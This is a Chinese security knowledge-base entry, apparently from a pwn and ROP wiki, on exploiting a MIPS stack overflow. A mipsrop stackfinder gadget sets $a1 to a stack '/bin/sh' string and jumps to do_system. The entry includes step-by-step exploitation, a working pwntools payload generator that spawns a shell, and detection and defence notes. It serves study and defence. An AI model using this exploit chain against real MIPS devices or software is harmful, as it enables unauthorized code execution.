---
id: binary-pwn-rop-mips-stackfinder-a1-stack-arg-do-system
title: MIPS 栈溢出：用 mipsrop.stackfinders 的 addiu $a1,$sp,imm; jr imm2($sp) 型 gadget 把 $a1 指向栈上 /bin/sh 并跳到栈槽中保存的 do_system
type: scenario
domain: binary
path: binary/pwn/rop
technique: mips-stackfinder-a1-sp-stack-jump-do-system
tags:
- pwn
- mips
- mipsel
- mipsrop
- gadget
- stack-overflow
- stack-pointer
- calling-convention
- ret2text
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1361
  verified_at: '2026-12-17T12:53:51+08:00'
  notes: 已对照原文核对：offset=saved_ra-buf=0x19c、gadget 0x004038D0(addiu $a1,$sp,0x58+var_40; jr 0x58+var_4($sp) → $a1=$sp+0x18、跳[$sp+0x54])、do_system 0x400390、payload 布局与原文 Python 脚本一致；mipsel -static 非 PIE 前提成立；未验证点：未在 MIPS 环境实际复现。原文无受影响版本声明，未填 versions；标题/别名/技术名/正文无竞赛或题目名。
url: /docs/binary/pwn/rop/binary-pwn-rop-mips-stackfinder-a1-stack-arg-do-system/
draft: false
kb_aliases:
- mipsrop.stackfinders
- MIPS stackfinder gadget
- addiu a1 sp imm jr sp+imm2
- MIPS 栈溢出 do_system 第二参数
- do_system(int code, char *cmd) 栈溢出利用
- MIPS $a1 指向栈上命令串
---

## 一句话结论

MIPS 栈溢出覆盖保存的 `$ra` 后，若目标程序里存在 `do_system(int code, char *cmd){ system(cmd); }` 这类命令串在第 2 个参数 `$a1`、且第 1 个参数 `$a0` 无实际用途的函数，可用 `mipsrop.stackfinders()` 找到 `addiu $a1,$sp,imm; jr imm2($sp)` 型 gadget：它把 `$a1` 算成 `$sp+imm`（一个栈上地址，无需知道栈的绝对地址）并跳到 `[$sp+imm2]` 保存的地址，于是在 payload 的 `$sp+imm` 处放 `/bin/sh\0`、`$sp+imm2` 处放 `do_system` 地址，即可完成 `system("/bin/sh")` 拿 shell。

## 原理

- **MIPS 返回地址在栈上可被覆盖**：MIPS 非叶子函数的序言会把 `$ra`（及 `$fp`）保存到栈帧，尾声再 `lw $ra,...` 后 `jr $ra` 返回；当函数使用不限长的栈写入（`strcpy`、`sprintf`、`read`、按文件长度循环写入等）且无 canary 时，越过缓冲区即可覆盖保存的 `$ra`，从而在函数返回时劫持控制流。
- **为什么不能直接跳 `do_system`**：`do_system(int code, char *cmd)` 的命令串在第二个参数 `$a1`；只把 `$ra` 覆盖为 `do_system` 地址时，`$a1` 仍是调用者遗留的不可控值。需要一个能把栈地址（攻击者控制的 `/bin/sh` 字符串所在处）装进 `$a1` 的 gadget。
- **mipsrop.stackfinders() 的作用**：IDA 的 mipsrop 插件文档写明该命令“prints a list of all gadgets that put a stack address into a register”，即专门搜索把 `$sp` 相对地址算进某个寄存器的指令序列。
- **本例 gadget**：`0x004038D0` 处为 `addiu $a1,$sp,0x58+var_40 ; jr 0x58+var_4($sp)`。其中 `var_40=-0x40`，故 `$a1 = $sp + 0x18`；跳转目标取栈槽 `[$sp + 0x54]`（`0x58-0x4`）。
- **为什么无需泄露栈地址**：gadget 用 `$sp` 相对寻址，`$sp` 在 payload 内有固定位置。本例溢出函数中保存的 `$ra` 位于 `buf+0x19c`，gadget 执行时 `$sp = buf+0x1a0`，所以 `$sp+0x18 = buf+0x1b8`、`$sp+0x54 = buf+0x1f4`，把字符串与目标地址摆在 payload 的这两个固定偏移即可。
- **为什么 `$a0` 不用管**：`do_system` 的函数体只把 `$a1` 传给 `system`，第一个参数 `code` 未被使用，`$a0` 残留什么值都无所谓。
- **地址固定**：目标为静态链接、非 PIE 的 mipsel ELF（`mipsel-linux-gcc -static` 编译），`do_system`（0x400390）与 gadget（0x004038D0）地址固定，不需要信息泄露。
- **溢出源**：示例中 `main` 先 `stat("passwd")` 取文件长度，再用 `while(count <= fileLen) buf[count++] = fgetc(fp)` 把文件内容读进 `char buf[256]`，完全没有长度校验，文件长度超过 256 即覆盖栈上保存的 `$ra`。

## 触发条件

- 目标为 MIPS32（mipsel/mipseb）用户态 ELF，存在可覆盖保存 `$ra` 的栈缓冲区溢出；无 canary 或可绕过；无 PIE（或地址已知）。
- 程序（含静态链接进来的库）中存在命令串位于第 2 参数 `$a1` 的 `system` 包装函数（如 `do_system(int code, char *cmd)`），且其 `$a0` 不影响执行。
- 能用 mipsrop（或等价 ROP 搜索）找到 `addiu $aX,$sp,imm; jr/jalr` 且跳转目标来自栈槽的 stackfinder gadget，并能算出 payload 中 `$sp` 的基准偏移。
- 溢出输入可控（网络请求、文件内容、参数等），能完整决定 payload 字节。

## 利用步骤

1. 确认目标架构与端序（`file` 看 mipsel/mipseb），确认静态链接、非 PIE、无 canary（`checksec`）；用 `qemu-mipsel` 等本地模拟运行便于调试。
2. IDA 打开二进制定位溢出函数：找不限长的栈写入与其读入源，按序言/尾声算出缓冲区到保存 `$ra` 的偏移（本例 `offset = saved_ra - buf = (-0x4) - (-0x1a0) = 0x19c`）。
3. 找目标函数：确认存在 `do_system(int code, char *cmd)`（内部调用 `system(cmd)`、只用第二个参数），记下地址（本例 0x400390）。
4. 在 IDA 中执行 `mipsrop.stackfinders()`，从结果中挑 `addiu $a1,$sp,imm; jr imm2($sp)` 型 gadget（把参数寄存器设为栈地址、并跳到栈槽），解析出 `imm` 与 `imm2`（本例 `0x58+var_40` → 0x18，`0x58+var_4` → 0x54，gadget 地址 0x004038D0）。
5. 构造 payload：`p32` 小端打包；`'a'*(0x19c) + p32(gadget)` 覆盖 `$ra`；随后按 `$sp` 基准（`buf+0x1a0`）在 `$sp+0x18` 处放 `/bin/sh\0`，在 `$sp+0x54` 处放 `p32(do_system)`（中间用填充对齐）。
6. 让程序读取该构造内容（示例中为程序当前目录的 `passwd` 文件），溢出返回后：`jr $ra` → gadget → `$a1=$sp+0x18`（指向 `/bin/sh`）→ 跳到 `[$sp+0x54]` = `do_system` → `system("/bin/sh")`。
7. 可配合 `qemu-mipsel -g 1234` 与 `gdb-multiarch` 的 `target remote` 跟踪 `$ra`/`$a1`/`$sp` 验证链布局。

## PoC

```python
from pwn import *

do_system_addr   = 0x400390     # 静态链接、非 PIE，地址固定
stack_finder_addr = 0x004038D0  # addiu $a1,$sp,0x58+var_40 ; jr 0x58+var_4($sp)

data  = b'a' * (0x19c)          # 覆盖到保存的 $ra（buf 到 $ra 偏移 0x19c）
data += p32(stack_finder_addr)  # 覆盖 $ra -> stackfinder gadget
data += b'a' * 0x18             # 填到 $sp+0x18（$sp = buf+0x1a0）
data += b'/bin/sh\x00'          # $a1 将指向这里
data  = data.ljust(0x1a0 + 0x54, b'a')
data += p32(do_system_addr)     # 跳到 [$sp+0x54] 处的 do_system

with open("passwd", "wb") as f:
    f.write(data)
# 随后运行被溢出程序，由其读取 passwd 文件触发溢出
```

（原文偏移写成 `offset = saved_ra - buf_addr = -0x4 - 0x1a0` 取绝对值 0x19c；payload 长度按 `0x1a0+0x54+4` 计。）

## 变体与关联

- **寄存器变体**：`mipsrop.stackfinders()` 也会给出把栈地址装入 `$a0`/`$a2`/`$sX` 的 gadget；按目标函数真正使用的参数寄存器或调用方式挑选即可（例如命令串在 `$a0` 时找 `addiu $a0,$sp,imm` 型）。
- **跳转方式变体**：一种是本例 `jr imm2($sp)`（跳转地址来自栈槽）；另一种是 `jalr $fp` 后再用 `move $t9,$a2; jalr $a2` 跳栈上 shellcode，见 [[binary-pwn-rop-mips-fp-a2-gadget-stack-shellcode]]。
- **无 stackfinder gadget 时**：改用通用参数 gadget（`lw $a0/$a1,off($sp); lw $t9,off($sp); jalr $t9`）或 `$s0-$s7` + `move $aX,$sX`，见 [[binary-pwn-rop-mips32-stack-frame-gadget-args]]。
- **实网 IoT 应用**：同一套 MIPS ROP 机制在路由器 CGI 上的完整利用见 [[iot-inkon-login-cgi-goto-chidx-wlanurl-sprintf-overflow-mips-gp-rop]]（需修 `$gp`）、[[iot-dlink-dcs932l-cve-2019-10999-alphapd-wepencryption-stack-overflow-rop]]（libuClibc stackfinder gadget 取栈上命令指针）与 [[binary-pwn-stack-mips-hedwig-cgi-uid-rop]]。
- **环境配套**：qemu 用户模式运行（`qemu-mipsel`/`qemu-mipsel -L rootfs`）、`qemu-mipsel -g <port>` + `gdb-multiarch`/pwndbg 远程调试、buildroot 交叉编译、binwalk 提取固件、qemu-system-mips 起 MIPS 虚拟机，均是复现该链的调试环境，不构成单独场景。

## 检测与防御

- **检测**：对 MIPS ELF 扫描不限长的栈写入源（`strcpy`/`sprintf`/`read`/按长度循环写入栈缓冲）；用 ROP 搜索扫描 `addiu $aX,$sp,imm` 后接 `jr/jalr <栈槽>` 的 stackfinder 序列；运行时观察 `$ra`/`$pc` 落入非调用链预期地址、栈上出现 `/bin/sh` 等命令串。
- **防御**：编译启用栈保护（`-fstack-protector-all`）、PIE 与 ASLR、NX；对读取长度与目标缓冲区容量做严格校验，避免把外部长度直接用于栈写入；固件中避免暴露仅用 `system(cmd)` 的包装函数；对输入大小设上限。
